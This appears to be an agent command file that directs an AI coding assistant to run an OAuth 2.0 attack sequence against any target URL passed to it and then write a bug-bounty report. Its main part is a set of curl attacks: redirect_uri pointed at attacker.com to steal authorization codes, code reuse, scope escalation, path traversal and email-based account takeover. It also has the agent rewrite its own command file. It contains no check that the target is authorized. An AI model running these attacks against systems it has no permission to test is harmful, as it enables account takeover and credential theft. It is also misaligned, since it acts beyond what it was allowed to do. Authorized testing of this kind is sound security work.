# OAuth — OAuth 2.0 Misconfiguration

Target: $ARGUMENTS

Execute a full OAuth 2.0 vulnerability assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "oauth"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find OAuth flows:
- "Login with Google/Facebook/GitHub" buttons
- Endpoints: /oauth, /auth, /authorize, /callback, /oauth/callback, /oauth2
- Query params: client_id, redirect_uri, response_type, scope, state, code
- Fetch the authorization URL from source code / JS

---

## Phase 3 — Attack

### Attack 1 — Open Redirect via redirect_uri
```bash
# Replace redirect_uri with external domain:
curl -s "https://target.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=https://attacker.com&response_type=code&scope=openid"

# Try partial match bypass:
curl -s "https://target.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=https://attacker.com.target.com&response_type=code"
curl -s "https://target.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=https://target.com.attacker.com&response_type=code"
```
If the auth server redirects to the attacker domain with the code = auth code theft.

### Attack 2 — State Parameter Missing / Predictable
```bash
# Check if state parameter is required:
curl -s "https://target.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=https://target.com/callback&response_type=code"
# No state = CSRF on OAuth flow = account takeover
```

### Attack 3 — Authorization Code Reuse
After getting a valid code, use it twice:
```bash
curl -s -X POST https://target.com/oauth/token \
  -d "code=VALID_CODE&grant_type=authorization_code&redirect_uri=https://target.com/callback"
# Try same code again:
curl -s -X POST https://target.com/oauth/token \
  -d "code=VALID_CODE&grant_type=authorization_code&redirect_uri=https://target.com/callback"
# If second request also returns token = code reuse vulnerability
```

### Attack 4 — Scope Escalation
Request higher privileges than granted:
```bash
curl -s "https://target.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=https://target.com/callback&response_type=code&scope=admin openid profile email"
curl -s "https://target.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=https://target.com/callback&response_type=code&scope=read:all write:all delete:all"
```

### Attack 5 — redirect_uri Path Traversal
```bash
curl -s "https://target.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=https://target.com/callback/../evil&response_type=code"
curl -s "https://target.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=https://target.com/callback%2F..%2Fevil&response_type=code"
```

### Attack 6 — Token Leakage via Referer
If token is in URL fragment and page loads external resources:
```bash
# Check if access_token appears in URL (response_type=token):
curl -s "https://target.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=https://target.com/callback&response_type=token"
# If access_token in URL and page has third-party resources = Referer leakage
```

### Attack 7 — OAuth Account Takeover via Email Mismatch
If the app links OAuth accounts by email without verification:
1. Register account with email victim@target.com using password
2. Link OAuth provider with same email from attacker-controlled provider
3. Check if OAuth login grants access to victim's account

---

## Phase 4 — Confirm

Confirmed if:
- redirect_uri accepts external domain and auth code is delivered there
- State parameter missing — CSRF flow to link attacker account to victim
- Auth code accepted twice
- Scope escalation granted elevated permissions

---

## Phase 5 — Report

No confirmed findings: print "No confirmed OAuth vulnerabilities on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# OAuth Misconfiguration — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Which OAuth attack succeeded, impact}

## Vulnerable Endpoint
{Authorization URL / callback URL}

## Proof of Concept

### Malicious Authorization URL
```
{full URL demonstrating the attack}
```

### Curl Command
```bash
{curl command showing exploitation}
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
{redirect to attacker.com with code= / token= in URL}
```

## Attack Flow
1. {Step 1}
2. {Step 2}
3. {Account compromise achieved}

## Impact
{Concrete — auth code stolen → access token obtained → full account access without victim's password}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Strictly validate redirect_uri against exact registered URIs. Enforce state parameter. Use PKCE for public clients. Make auth codes single-use and short-lived.
```

---

## Phase 6 — Self-Update

Append new confirmed OAuth attack vectors to C:\Users\Harikrishna_Valugond\.claude\commands\oauth.md.
